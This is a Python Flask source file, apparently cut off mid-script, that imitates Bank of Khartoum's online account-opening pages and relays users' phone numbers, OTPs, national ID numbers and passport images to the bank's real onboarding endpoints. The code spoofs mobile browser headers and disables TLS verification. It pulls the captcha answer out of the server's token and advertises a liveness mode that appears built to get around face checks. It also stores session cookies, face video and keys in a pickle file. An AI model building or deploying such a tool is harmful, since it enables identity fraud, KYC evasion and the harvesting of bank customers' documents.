#!/usr/bin/env python3
# app.py — Bank of Khartoum onboarding — passive still liveness, no head-move
# lang: Python, file: app.py, target: Python 3.10+
# build: pip install -r requirements.txt && gunicorn app:app
from __future__ import annotations

import base64
import hashlib
import io
import json
import os
import pathlib
import pickle
import threading
import time
import uuid

import requests
import urllib3
from flask import Flask, Response, jsonify, request, session
from PIL import Image

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from ecdsa import NIST256p, SigningKey
    _HAS_ECDSA = True
except Exception:
    _HAS_ECDSA = False

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "bok-2026-change-this-secret-key")
app.config["MAX_CONTENT_LENGTH"] = 256 * 1024 * 1024
app.config["JSON_AS_ASCII"] = False
app.config["SESSION_COOKIE_SECURE"] = os.environ.get("COOKIE_SECURE", "1") == "1"
app.config["SESSION_COOKIE_HTTPONLY"] = True
app.config["SESSION_COOKIE_SAMESITE"] = "Lax"
app.config["PERMANENT_SESSION_LIFETIME"] = 3600 * 4

BASE = "https://onlineaccount.bok-sd.com"
UA_BASE = "https://onlineaccount.bok-sd.com:18443/"
LV_BASE = "https://onlineaccount.bok-sd.com:20443"
HOST_APP_ID = "https://bankofkhartoum.com"

_STATIC_HEADER = (
    '{"buffer":"BAhINMphybWPjFhUdgfrsZJ1GwHis/wa4ZRmfJDq+63orENErsr'
    '+vcZtNLYcRLfZbVZvo/shS3S9WkE1DZRS/ow=","curveType":"prime256v1",'
    '"keyType":"publicKey"}'
)

_CH_UA = '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"'
_CH_UA_PLATFORM = '"Android"'
_CH_UA_MOBILE = "?1"
_UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
       "(KHTML, like Gecko) Chrome/159.0.0.0 Mobile Safari/537.36")
_ACCEPT_ENC = "gzip, deflate, br, zstd"
_ACCEPT_LANG = "ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7"
_ACCEPT_JSON = "application/json, text/plain, */*"

_DATA_DIR = pathlib.Path(os.environ.get("BOK_DATA_DIR", "/tmp"))
_SESS_FILE = _DATA_DIR / "bok_sessions.pkl"
_LOCK = threading.Lock()

_SESSIONS: dict = {}
_CLIENT_KEYS: dict = {}
_VIDEO_RAW: dict = {}
_COOKIES: dict = {}


def log(*a):
    print("[*]", *a, flush=True)


def _save_state():
    try:
        _DATA_DIR.mkdir(parents=True, exist_ok=True)
        with _LOCK:
            data = {
                "keys": {k: {"priv": v["priv"].to_string().hex() if v["priv"] else None,
                             "header": v["header"]} for k, v in _CLIENT_KEYS.items()},
                "video": {k: base64.b64encode(v).decode("ascii") for k, v in _VIDEO_RAW.items()},
                "cookies": _COOKIES,
            }
        tmp = _SESS_FILE.with_suffix(".tmp")
        with tmp.open("wb") as f:
            pickle.dump(data, f)
        tmp.replace(_SESS_FILE)
    except Exception as e:
        log("save_state failed:", e)


def _load_state():
    global _COOKIES
    try:
        if not _SESS_FILE.exists():
            return
        with _SESS_FILE.open("rb") as f:
            data = pickle.load(f)
        _COOKIES = data.get("cookies", {}) or {}
        for uid, ck in _COOKIES.items():
            s = requests.Session()
            s.verify = False
            s.headers.update(_session_headers())
            for k, v in ck.items():
                s.cookies.set(k, v)
            _SESSIONS[uid] = s
        for k, v in (data.get("keys") or {}).items():
            priv = None
            if v.get("priv") and _HAS_ECDSA:
                try:
                    from ecdsa import SigningKey
                    priv = SigningKey.from_string(bytes.fromhex(v["priv"]), curve=NIST256p)
                except Exception:
                    pass
            _CLIENT_KEYS[k] = {"priv": priv, "header": v.get("header", _STATIC_HEADER)}
        for k, v in (data.get("video") or {}).items():
            try:
                _VIDEO_RAW[k] = base64.b64decode(v)
            except Exception:
                pass
        log(f"loaded state: sessions={len(_SESSIONS)} keys={len(_CLIENT_KEYS)}")
    except Exception as e:
        log("load_state failed:", e)


def _save_cookies(uid, s):
    try:
        _COOKIES[uid] = requests.utils.dict_from_cookiejar(s.cookies)
        _save_state()
    except Exception as e:
        log("save_cookies:", e)


def _session_headers():
    return {
        "User-Agent": _UA,
        "Accept": _ACCEPT_JSON,
        "Content-Type": "application/json",
        "Origin": BASE,
        "Referer": BASE + "/",
        "sec-ch-ua": _CH_UA,
        "sec-ch-ua-platform": _CH_UA_PLATFORM,
        "sec-ch-ua-mobile": _CH_UA_MOBILE,
        "Accept-Encoding": _ACCEPT_ENC,
        "Accept-Language": _ACCEPT_LANG,
    }


def _json_headers(extra: dict | None = None) -> dict:
    h = {
        "User-Agent": _UA,
        "Accept": _ACCEPT_JSON,
        "Content-Type": "application/json",
        "sec-ch-ua": _CH_UA,
        "sec-ch-ua-platform": _CH_UA_PLATFORM,
        "sec-ch-ua-mobile": _CH_UA_MOBILE,
        "Origin": BASE,
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": BASE + "/",
        "Accept-Encoding": _ACCEPT_ENC,
        "Accept-Language": _ACCEPT_LANG,
    }
    if extra:
        h.update(extra)
    return h


def _liveness_headers(extra: dict | None = None) -> dict:
    h = {
        "User-Agent": _UA,
        "Accept": "*/*",
        "sec-ch-ua": _CH_UA,
        "sec-ch-ua-platform": _CH_UA_PLATFORM,
        "sec-ch-ua-mobile": _CH_UA_MOBILE,
        "Origin": BASE,
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Dest": "empty",
        "Referer": BASE + "/",
        "Accept-Encoding": _ACCEPT_ENC,
        "Accept-Language": _ACCEPT_LANG,
    }
    if extra:
        h.update(extra)
    return h


_load_state()


def normalize_mobile(m):
    m = (m or "").strip().replace(" ", "").replace("-", "").replace("+", "")
    if m.startswith("0"):
        m = "249" + m[1:]
    elif not m.startswith("249"):
        m = "249" + m
    return m


def get_session(uid=None):
    if not uid:
        uid = session.get("user_id")
    if uid and uid in _SESSIONS:
        return _SESSIONS[uid]
    s = requests.Session()
    s.verify = False
    s.headers.update(_session_headers())
    if uid:
        _SESSIONS[uid] = s
        if uid in _COOKIES:
            for k, v in _COOKIES[uid].items():
                s.cookies.set(k, v)
    return s


def decode_captcha(tok):
    try:
        p = tok.split(".")[1]
        p += "=" * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p)).get("captcha_text")
    except Exception:
        return None


def get_client_key(uid):
    if uid in _CLIENT_KEYS:
        return _CLIENT_KEYS[uid]["priv"], _CLIENT_KEYS[uid]["header"]
    if _HAS_ECDSA:
        sk = SigningKey.generate(curve=NIST256p)
        pub = b"\x04" + sk.verifying_key.to_string()
        header = json.dumps({
            "buffer": base64.b64encode(pub).decode(),
            "curveType": "prime256v1",
            "keyType": "publicKey",
        }, separators=(",", ":"))
    else:
        sk = None
        header = _STATIC_HEADER
    _CLIENT_KEYS[uid] = {"priv": sk, "header": header}
    _save_state()
    return sk, header


def compress_image_b64(b64, max_side=1280, q=85):
    if "," in b64[:80] and b64.startswith("data:"):
        b64 = b64.split(",", 1)[1]
    try:
        raw = base64.b64decode(b64, validate=True)
    except Exception:
        return b64
    try:
        img = Image.open(io.BytesIO(raw))
        img.load()
        if img.mode != "RGB":
            img = img.convert("RGB")
        w, h = img.size
        if max(w, h) > max_side:
            r = max_side / max(w, h)
            img = img.resize((int(w * r), int(h * r)), Image.LANCZOS)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=q, optimize=True)
        out = base64.b64encode(buf.getvalue()).decode("ascii")
        if len(out) > 3 * 1024 * 1024:
            buf = io.BytesIO()
            img.save(buf, format="JPEG", quality=65, optimize=True)
            out = base64.b64encode(buf.getvalue()).decode("ascii")
        return out
    except Exception:
        return b64


def jresp(r, ok_status=True):
    try:
        j = r.json()
    except Exception:
        return json.dumps(
            {"error": "non-json", "status": r.status_code, "raw": r.text[:500]},
            ensure_ascii=False,
        ), 400
    if not ok_status:
        return json.dumps(j, ensure_ascii=False, indent=2), (200 if r.ok else 400)
    ok = j.get("ResultMessage", {}).get("status") == "00"
    return json.dumps(j, ensure_ascii=False, indent=2), (200 if ok else 400)


def empty_payload(uid):
    qs = [
        "FirstName in English", "SecondName in English",
        "ThirdName in English", "LastName in English",
        "FirstName in Arabic", "SecondName in Arabic",
        "ThirdName in Arabic", "LastName in Arabic",
        "National ID No", "Date of Birth", "Mother's FullName",
        "Customer's FullName", "Gender", "Area", "City", "District",
        "Details(Street, Block, House No etc)", "Country of Birth",
        "Nationality", "Country of Residence", "Educational Qualification",
        "Employment Status", "Primary Source of Income", "Marital Status",
        "Employer Name", "Currency(s)", "CIF Type", "Account Type",
        "Branch", "No of Spouse", "No of Children", "Language Preference",
        "Additional Income Source", "Monthly Income",
        "Politically Exposed", "First Degree Relative Politically Exposed",
        "US Citizen", "US Born", "US Address", "US Phone",
        "US Transfer", "US Power of Attorney",
    ]
    return {
        "UserID": uid, "language": "Arabic",
        "formjson": {"customerdetails": [{"Question": q, "Answer": ""} for q in qs]},
        "Signature": "",
    }


def server_form_values():
    ocr = session.get("fetch_result") or session.get("ocr") or {}
    d = session.get("details") or {}

    def pick(*keys, default=""):
        for k in keys:
            v = ocr.get(k) or d.get(k)
            if v not in (None, ""):
                return v
        return default

    en1 = pick("SUDANPASSPORT - E_first_name")
    en2 = pick("SUDANPASSPORT - E_second_name")
    en3 = pick("SUDANPASSPORT - E_third_name")
    en4 = pick("SUDANPASSPORT - E_last_name")
    if not any([en1, en2, en3, en4]):
        full = pick("SUDANPASSPORT - FULLNAME", "SUDANPASSPORT - EnglishName")
        if full:
            parts = full.split() + [""] * 4
            en1, en2, en3, en4 = parts[0], parts[1], parts[2], parts[3]

    doc_num = pick("SUDANPASSPORT - Passport_Num", "SUDANPASSPORT - NID_Num",
                   "SUDANPASSPORT - IDNumber")
    dob = pick("SUDANPASSPORT - BIRTH_DATE", "SUDANPASSPORT - DateOfBirth")
    issue_date = pick("SUDANPASSPORT - ISSUE_DATE", "SUDANPASSPORT - IssueDate")
    expiry_date = pick("SUDANPASSPORT - Expiry_DATE", "SUDANPASSPORT - ExpiryDate")
    place = pick("SUDANPASSPORT - POI", "SUDANPASSPORT - IssuePlace")
    pob = pick("SUDANPASSPORT - POB", "SUDANPASSPORT - CountryOfBirth")
    nat = pick("SUDANPASSPORT - Nationality", "SUDANPASSPORT - Sudan", default="السودان")

    g_raw = pick("SUDANPASSPORT - Gender_Arabic", "SUDANPASSPORT - Gender")
    if g_raw in ("ذكر", "أنثى"):
        gender_ar = g_raw
    elif str(g_raw).lower() in ("male", "m", "ذكر"):
        gender_ar = "ذكر"
    elif str(g_raw).lower() in ("female", "f", "أنثى"):
        gender_ar = "أنثى"
    else:
        gender_ar = "ذكر"

    full_ar = pick("SUDANPASSPORT - CustomerFullNameAr", "SUDANPASSPORT - FULLNAME")
    mother_ar = pick("SUDANPASSPORT - CustomerMotherFullNameAr")
    address = pick("SUDANPASSPORT - CustomerAddress", "SUDANPASSPORT - Address")

    values = {
        "en1": en1, "en2": en2, "en3": en3, "en4": en4,
        "doc_number": doc_num, "dob": dob,
        "issue_date": issue_date, "expiry_date": expiry_date,
        "issue_place": place, "birth_country": pob, "nationality": nat,
        "marital": pick("SUDANPASSPORT - MaritalStatus", "marital"),
        "employer": d.get("employer", ""),
        "account_type": pick("SUDANPASSPORT - AccountType", "account_type", default="حساب توفير/ إدخاري"),
        "branch": pick("SUDANPASSPORT - Branch", "branch", default="الرميلة"),
        "_full_ar": full_ar, "_mother_ar": mother_ar,
        "_address": address, "_gender": gender_ar,
        "_nid": pick("SUDANPASSPORT - NID_Num"),
    }
    locked = {k: bool(v) for k, v in values.items() if not k.startswith("_")}
    has_en = any(values[f"en{i}"] for i in range(1, 5))
    for i in range(1, 5):
        locked[f"en{i}"] = has_en and bool(values[f"en{i}"])
    return values, locked, ocr, d


@app.errorhandler(413)
def on_413(e):
    return json.dumps({"stage": "flask-limit", "error": "الطلب تعدّى حد Flask"}, ensure_ascii=False), 413


_INDEX_HTML = r"""<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>مرحبا بك في خدمة فتح الحسابات الالكترونية من بنك الخرطوم</title>
<script>
(function loadRegula(){
  const urls = [
    'https://unpkg.com/@regulaforensics/vp-frontend-face-components@latest/dist/main.iife.js',
    'https://cdn.jsdelivr.net/npm/@regulaforensics/vp-frontend-face-components@latest/dist/main.iife.js',
    'https://unpkg.com/@regulaforensics/vp-frontend-face-components@5.8.0/dist/main.iife.js'
  ];
  let i = 0;
  function tryNext(){
    if (i >= urls.length) { window.__REGULA_FAILED__ = true; return; }
    const s = document.createElement('script');
    s.src = urls[i++]; s.async = true;
    s.onload = () => { window.__REGULA_LOADED__ = true; console.log('Regula CDN ok:', s.src); };
    s.onerror = () => { console.warn('Regula CDN failed:', s.src); tryNext(); };
    document.head.appendChild(s);
  }
  tryNext();
})();
</script>
<style>
:root{--g:#b4932f;--gd:#9a7c25;--gr:#4e9f3d;--bg:#fbfaf6;--tx:#2b2b2b;--mu:#7b7b7b;--bd:#e7e2d4;--rd:#c0392b;--fd:#fdfbf3}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--bg);color:var(--tx);font-family:"Segoe UI",Tahoma,Arial,sans-serif;font-size:15px;line-height:1.5}
body{display:flex;flex-direction:column;min-height:100vh;max-width:480px;margin:0 auto}
.top{background:#fff;padding:10px 14px;display:flex;align-items:center;gap:10px;border-bottom:1px solid #eee}
.logo{width:44px;height:44px;border-radius:50%;background:linear-gradient(135deg,#4e9f3d,#2f7c1f);color:#fff;font-weight:800;font-size:11px;display:flex;align-items:center;justify-content:center}
.brand .a{font-size:15px;font-weight:700;color:#1f2d16;line-height:1.1}
.brand .e{font-size:10.5px;color:#5c6b50;line-height:1.1}
.brand .t{font-size:9.5px;color:#8a8a8a;line-height:1.1}
.bar{height:4px;background:#eceae2}
.bar>i{display:block;height:100%;background:var(--g);width:0%;transition:width .3s}
.greet{padding:16px 18px 8px}
.greet h1{margin:0 0 3px;font-size:15px;font-weight:700;color:#1f2d16;line-height:1.35}
.greet p{margin:0;font-size:11.5px;color:var(--mu)}
.step{padding:14px 18px 6px;display:flex;flex-direction:column;gap:10px}
.row{display:flex;gap:10px;align-items:flex-start}
.dot{flex:0 0 30px;height:30px;border-radius:50%;background:#c9c2ae;color:#fff;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:13px;transition:.2s}
.row.active .dot{background:#c9a227;box-shadow:0 0 0 3px rgba(201,162,39,.18)}
.row.done .dot{background:var(--g)}
.row .txt .t{font-size:13.5px;font-weight:700;color:#2b2b2b}
.row.active .txt .t{color:var(--gd)}
.row .txt .s{font-size:11px;color:var(--mu);margin-top:2px}
.panel{margin:8px 14px 16px;background:#fff;border:1px solid var(--bd);border-radius:12px;padding:16px;box-shadow:0 2px 8px rgba(0,0,0,.03)}
.panel h2{font-size:15px;font-weight:700;color:#1f2d16;margin:0 0 10px}
.sub{font-size:12.5px;color:var(--mu);margin:0 0 12px}
.f{margin-bottom:12px}
.f label{display:block;font-size:12.5px;font-weight:700;color:#2b2b2b;margin-bottom:4px}
.f .req{color:var(--rd);margin-left:2px}
.f input,.f select{width:100%;padding:11px 12px;border:1px solid var(--bd);border-radius:4px;font-size:14.5px;background:var(--fd);color:var(--tx);outline:none;direction:rtl;font-family:inherit}
.f input:focus,.f select:focus{border-color:var(--g);background:#fff}
.f input:read-only{background:#f2efe6;color:#555}
.btn{display:inline-flex;align-items:center;justify-content:center;padding:10px 18px;border-radius:5px;border:none;font-size:13.5px;font-weight:700;cursor:pointer;font-family:inherit;transition:.15s;min-width:100px}
.btn.bg{background:var(--g);color:#fff}
.btn.bg:hover{background:var(--gd)}
.btn.bgh{background:#fff;border:1px solid #dcd6c4;color:#6b6b6b}
.btn.bgr{background:var(--gr);color:#fff}
.btn:disabled{opacity:.45;cursor:not-allowed}
.btns{display:flex;gap:10px;margin-top:14px;flex-wrap:wrap}
.radio-pair{display:flex;gap:20px;justify-content:flex-end;margin:10px 0 6px}
.radio-pair label{display:inline-flex;align-items:center;gap:8px;font-size:14px;font-weight:700;cursor:pointer}
.radio-pair input[type=radio]{accent-color:var(--g);width:16px;height:16px}
.otp{display:flex;gap:8px;justify-content:center;direction:ltr;margin:14px 0}
.otp input{width:44px;height:52px;text-align:center;font-size:22px;font-weight:700;border:1px solid var(--bd);border-radius:6px;background:var(--fd);color:var(--tx);outline:none}
.otp input:focus{border-color:var(--g);background:#fff}
.otp-timer{text-align:center;color:var(--mu);font-size:12px;margin:6px 0 2px}
.us{padding:10px 0;border-bottom:1px solid #f1ede2;display:flex;flex-direction:column;gap:6px}
.us:last-of-type{border-bottom:none}
.us .q{font-size:13px;color:#2b2b2b;font-weight:600}
.us .o{display:flex;gap:22px;justify-content:flex-start;margin-top:4px}
.us .o label{display:inline-flex;align-items:center;gap:6px;font-size:13px;color:#333;font-weight:600;cursor:pointer}
.us .o input[type=radio]{accent-color:var(--g);width:16px;height:16px}
.regula-box{background:#fff;border:1px solid var(--bd);border-radius:12px;overflow:hidden;min-height:480px;position:relative}
.regula-box face-liveness{display:block;width:100%;height:480px}
.msg{padding:10px 12px;border-radius:6px;font-size:12.5px;margin:10px 0;word-break:break-word}
.msg.ok{background:#eaf5e7;color:#2f7c1f;border:1px solid #c9e2c1}
.msg.err{background:#fdecea;color:#a11;border:1px solid #f4c5c0}
.msg.info{background:#eaf2fb;color:#1d4f86;border:1px solid #c7dbf3}
.msg.warn{background:#fff8e5;color:#8a6d1f;border:1px solid #f3e2b3}
.drop{border:2px dashed #c9c2ae;border-radius:10px;padding:26px 14px;text-align:center;background:#fff;cursor:pointer;transition:.15s}
.drop:hover{border-color:var(--g);background:#fdfbf3}
.drop .ic{width:44px;height:44px;margin:0 auto 8px;border-radius:10px;background:#eaf5e7;color:#3d8a2e;display:flex;align-items:center;justify-content:center;font-size:22px}
.drop .lb{font-size:13.5px;font-weight:700;color:#333}
.drop .h{font-size:11.5px;color:var(--mu);margin-top:6px}
.drop .b{color:#3b6fa8}
.fp{margin-top:10px;padding:8px 10px;border:1px solid var(--bd);border-radius:8px;background:#fafaf7;display:none}
.fp .r{display:flex;justify-content:space-between;font-size:12px;color:#444;margin-bottom:6px}
.fp .bar{height:5px;background:var(--bd);border-radius:3px;overflow:hidden}
.fp .bar>i{display:block;height:100%;background:#2a75bb;width:0%;transition:width .2s}
.foot{margin-top:auto;background:var(--g);color:#fff;padding:10px 14px;font-size:11.5px;display:flex;justify-content:space-between;align-items:center}
.foot a{color:#fff;text-decoration:none;margin-left:14px}
.load{position:fixed;inset:0;background:rgba(255,255,255,.92);display:none;flex-direction:column;align-items:center;justify-content:center;z-index:999}
.load.on{display:flex}
.load .dots{display:flex;gap:6px;margin-bottom:14px}
.load .dots i{width:9px;height:9px;border-radius:50%;background:#4e9f3d;animation:bk 1.2s infinite}
.load .dots i:nth-child(2){background:#c9a227;animation-delay:.15s}
.load .dots i:nth-child(3){background:#3b6fa8;animation-delay:.3s}
@keyframes bk{0%,80%,100%{opacity:.3;transform:scale(.8)}40%{opacity:1;transform:scale(1.05)}}
.load .txt{font-size:14px;color:#8a6d1f;font-weight:700}
@media (min-width:560px){body{max-width:480px;margin:0 auto;background:#ece9df}}
</style>
</head>
<body>
<div class="top">
  <div class="logo">بنكك</div>
  <div class="brand">
    <div class="a">بنك الخرطوم</div>
    <div class="e">Bank of Khartoum</div>
    <div class="t">أكبر بنك في السودان</div>
  </div>
</div>
<div class="bar"><i id="topProgress"></i></div>
<div class="greet">
  <h1>مرحبا بك في خدمة فتح الحسابات الالكترونية من بنك الخرطوم</h1>
  <p>اتبع الخطوات الخمس لإكمال إنشاء الحساب</p>
</div>
<div class="step" id="stepper">
  <div class="row" data-step="1"><div class="dot">1</div><div class="txt"><div class="t">تفاصيل أساسية</div><div class="s">أدخل كافة التفاصيل الخاصة بك</div></div></div>
  <div class="row" data-step="2"><div class="dot">2</div><div class="txt"><div class="t">OTP</div><div class="s">التحقق من الهاتف/البريد الإلكتروني</div></div></div>
  <div class="row" data-step="3"><div class="dot">3</div><div class="txt"><div class="t">تحميل إثبات الشخصية</div><div class="s">إثبات الشخصية</div></div></div>
  <div class="row" data-step="4"><div class="dot">4</div><div class="txt"><div class="t">فيديو مباشر</div><div class="s">التحقق من الوجه</div></div></div>
  <div class="row" data-step="5"><div class="dot">5</div><div class="txt"><div class="t">استمارة البنك</div><div class="s">أملأ بيانات الاستمارة المطلوبة</div></div></div>
</div>
<div class="panel" id="panel"></div>
<div class="foot">
  <div><a href="#">سياسة الخصوصية</a><a href="#">سياسة الخصوصية</a></div>
  <div>BOK 2024 ©</div>
</div>
<div class="load" id="load"><div class="dots"><i></i><i></i><i></i></div><div class="txt" id="loadTxt">جارٍ التحميل...</div></div>

<script>
const S={
  step:1,
  user:{uid:null,mobile:'',email:''},
  kycMethod:'nid', nid:'',
  ocr:null, fvstatus:false, fvconfidence:null, liveness_ok:false,
  livenessTx:null, livenessSid:null, livenessTag:'',
  otpTimer:null, otpSeconds:60,
  signatureFile:null, livenessBlob:null
};
const $ = id => document.getElementById(id);
const esc = v => String(v ?? '').replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
const show = t => { $('loadTxt').textContent = t || 'جارٍ التحميل...'; $('load').classList.add('on'); };
const hide = () => $('load').classList.remove('on');

function setProgress(){
  $('topProgress').style.width = ((S.step - 1) / 4 * 100) + '%';
  document.querySelectorAll('#stepper .row').forEach(r => {
    const s = +r.dataset.step;
    r.classList.toggle('active', s === S.step);
    r.classList.toggle('done', s < S.step);
    r.querySelector('.dot').textContent = s < S.step ? '✓' : String(s);
  });
}
function goPrev(){
  clearInterval(S.otpTimer);
  S.step = Math.max(1, S.step - 1);
  render();
}

/* ══════════ 1 ══════════ */
function renderStep1(){
  $('panel').innerHTML = `
    <h2>تفاصيل أساسية</h2>
    <p class="sub">أدخل رقم الهاتف والبريد الإلكتروني لبدء التسجيل.</p>
    <div class="f"><label><span class="req">*</span> رقم الموبايل</label>
      <input id="f_mobile" type="tel" value="${esc(S.user.mobile)}" placeholder="249116043930" inputmode="numeric"></div>
    <div class="f"><label><span class="req">*</span> البريد الإلكتروني</label>
      <input id="f_email" type="email" value="${esc(S.user.email)}" placeholder="name@gmail.com"></div>
    <div class="msg" id="m1"></div>
    <div class="btns"><button class="btn bg" onclick="doRegister()">التالي</button></div>`;
}
async function doRegister(){
  const m = $('m1'); m.className='msg'; m.textContent='';
  const mobile = $('f_mobile').value.trim(), email = $('f_email').value.trim();
  if (!mobile || !email) { m.className='msg err'; m.textContent='املأ الحقول'; return; }
  show('جارٍ التسجيل...');
  try {
    const fd = new FormData(); fd.append('mobile', mobile); fd.append('email', email);
    const r = await fetch('/register', {method:'POST', body:fd, credentials:'same-origin'});
    const t = await r.text(); let j=null; try { j = JSON.parse(t); } catch {}
    if (!r.ok || !j?.ok) { m.className='msg err'; m.textContent = j?.error || t.slice(0,220); return; }
    S.user = { uid: j.UserId, mobile, email };
    S.step = 2; render();
  } finally { hide(); }
}

/* ══════════ 2 ══════════ */
function renderStep2(){
  $('panel').innerHTML = `
    <h2>OTP</h2>
    <p class="sub">تم إرسال رسالة نصية قصيرة تحتوي على رمز التحقق OTP إلى البريد الالكتروني ورقم الموبايل الخاص بك</p>
    <p style="font-size:13px;font-weight:700;text-align:center;margin:10px 0 0">أدخل كلمة المرور لمرة واحدة</p>
    <div class="otp" id="otpRow">
      ${Array.from({length:6}).map((_,i)=>`<input type="text" inputmode="numeric" maxlength="1" data-i="${i}" value="0">`).join('')}
    </div>
    <div class="otp-timer" id="otpTimer">إعادة إرسال الرمز السري (OTP) 59:59 ثواني متبقية</div>
    <div class="msg" id="m2"></div>
    <div class="btns">
      <button class="btn bgh" onclick="goPrev()">خطوة سابقة</button>
      <button class="btn bg" onclick="doOtp()">التالي</button>
    </div>`;
  const inputs = [...document.querySelectorAll('#otpRow input')];
  inputs.forEach((el, i) => {
    el.addEventListener('input', () => {
      el.value = el.value.replace(/\D/g,'').slice(0,1);
      if (el.value && i < inputs.length - 1) inputs[i+1].focus();
    });
    el.addEventListener('keydown', e => {
      if (e.key === 'Backspace' && !el.value && i > 0) inputs[i-1].focus();
    });
  });
  S.otpSeconds = 60;
  clearInterval(S.otpTimer);
  S.otpTimer = setInterval(() => {
    S.otpSeconds = Math.max(0, S.otpSeconds - 1);
    const mm = String(Math.floor(S.otpSeconds/60)).padStart(2,'0');
    const ss = String(S.otpSeconds%60).padStart(2,'0');
    const el = $('otpTimer');
    if (el) el.textContent = `إعادة إرسال الرمز السري (OTP) ${mm}:${ss} ثواني متبقية`;
  }, 1000);
}
async function doOtp(){
  const m = $('m2'); m.className='msg'; m.textContent='';
  const code = [...document.querySelectorAll('#otpRow input')].map(i=>i.value||'').join('');
  if (code.length !== 6 || /\D/.test(code)) { m.className='msg err'; m.textContent='أدخل 6 أرقام'; return; }
  show('جارٍ التحقق...');
  try {
    const fd = new FormData(); fd.append('otp', code);
    const r = await fetch('/otp', {method:'POST', body:fd, credentials:'same-origin'});
    const t = await r.text(); let j=null; try { j = JSON.parse(t); } catch {}
    if (!r.ok || j?.ResultMessage?.status !== '00') {
      m.className='msg err'; m.textContent = j?.error || j?.ResultMessage?.message || t.slice(0,220);
      return;
    }
    clearInterval(S.otpTimer);
    S.step = 3; render();
  } finally { hide(); }
}

/* ══════════ 3 ══════════ */
function renderStep3(){
  $('panel').innerHTML = `
    <h2>تحميل إثبات الشخصية</h2>
    <p class="sub">اختر نوع الهوية لتحميلها.</p>
    <div class="radio-pair">
      <label><input type="radio" name="kycType" value="nid" ${S.kycMethod==='nid'?'checked':''}> رقم الهوية الوطنية</label>
      <label><input type="radio" name="kycType" value="passport" ${S.kycMethod==='passport'?'checked':''}> الجواز</label>
    </div>
    <div id="kycBody"></div>
    <div class="msg" id="m3"></div>
    <div class="btns">
      <button class="btn bgh" onclick="goPrev()">خطوة سابقة</button>
      <button class="btn bg" onclick="doKyc()">التالي</button>
    </div>`;
  document.querySelectorAll('input[name=kycType]').forEach(r => {
    r.addEventListener('change', () => { S.kycMethod = r.value; renderKycBody(); });
  });
  renderKycBody();
}
function renderKycBody(){
  const b = $('kycBody');
  if (S.kycMethod === 'nid') {
    b.innerHTML = `
      <div class="f"><label><span class="req">*</span> رقم الهوية الوطنية</label>
        <input id="f_nid" maxlength="11" inputmode="numeric" value="${esc(S.nid)}" placeholder="رقم الهوية الوطنية">
        <div style="font-size:11px;color:#c0392b;margin-top:3px">رقم الهوية الوطنية مطلوب</div></div>`;
  } else {
    b.innerHTML = `
      <div class="f"><label><span class="req">*</span> صورة الجواز</label>
        <input id="f_passport" type="file" accept="image/*"></div>`;
  }
}
async function doKyc(){
  const m = $('m3'); m.className='msg'; m.textContent='';
  if (S.kycMethod === 'nid') {
    const nid = $('f_nid').value.trim();
    if (!/^\d{11}$/.test(nid)) { m.className='msg err'; m.textContent='الرقم الوطني لازم 11 رقماً'; return; }
    S.nid = nid;
    show('جارٍ التحقق...');
    try {
      const fd = new FormData(); fd.append('national_id', nid);
      const r = await fetch('/kyc', {method:'POST', body:fd, credentials:'same-origin'});
      const t = await r.text(); let j=null; try { j = JSON.parse(t); } catch {}
      if (!r.ok || j?.ResultMessage?.status !== '00') {
        m.className='msg err'; m.textContent = j?.error || j?.ResultMessage?.message || t.slice(0,220);
        return;
      }
      S.ocr = j?.ResultMessage?.result || {};
      S.step = 4; render();
    } finally { hide(); }
    return;
  }
  const f = $('f_passport').files[0];
  if (!f) { m.className='msg err'; m.textContent='اختر صورة الجواز'; return; }
  show('جارٍ ضغط الصورة ورفعها...');
  try {
    const b64 = await fileToB64(f, 1280, 0.85);
    const fd = new FormData(); fd.append('passport_b64', b64);
    const r = await fetch('/kyc-passport-b64', {method:'POST', body:fd, credentials:'same-origin'});
    const t = await r.text(); let j=null; try { j = JSON.parse(t); } catch {}
    if (!(r.ok && j?.ocr?.ResultMessage?.status === '00')) {
      m.className='msg err'; m.textContent = j?.error || t.slice(0,220);
      return;
    }
    S.ocr = j?.ocr?.ResultMessage?.result || {};
    S.step = 4; render();
  } finally { hide(); }
}
function fileToB64(file, maxSide = 1280, q = 0.85){
  return new Promise((res, rej) => {
    const img = new Image(), url = URL.createObjectURL(file);
    img.onload = () => {
      URL.revokeObjectURL(url);
      let { width:w, height:h } = img;
      const sc = Math.min(1, maxSide / Math.max(w, h));
      const cw = Math.round(w*sc), ch = Math.round(h*sc);
      const cv = document.createElement('canvas');
      cv.width = cw; cv.height = ch;
      cv.getContext('2d').drawImage(img, 0, 0, cw, ch);
      res(cv.toDataURL('image/jpeg', q).split(',')[1]);
    };
    img.onerror = () => { URL.revokeObjectURL(url); rej(new Error('صورة غير مدعومة')); };
    img.src = url;
  });
}

/* ══════════ 4 — Regula FaceLiveness — passive still + auto-finish ══════════ */
let _finishFired = false;

function renderStep4(){
  _finishFired = false;
  $('panel').innerHTML = `
    <h2>فيديو مباشر</h2>
    <p class="sub">التحقق من الوجه — ابقَ ثابتاً أمام الكاميرا.</p>
    <div id="regulaWrap"></div>
    <div class="msg" id="m4"></div>
    <div class="btns">
      <button class="btn bgh" onclick="goPrev()">خطوة سابقة</button>
    </div>`;
  mountRegula();
}

async function mountRegula(){
  const wrap = $('regulaWrap');
  if (!wrap) return;
  show('جارٍ تهيئة Liveness...');

  let j = null;
  try {
    const r = await fetch('/liveness-start', {method:'POST', credentials:'same-origin'});
    const t = await r.text();
    try { j = JSON.parse(t); } catch {}
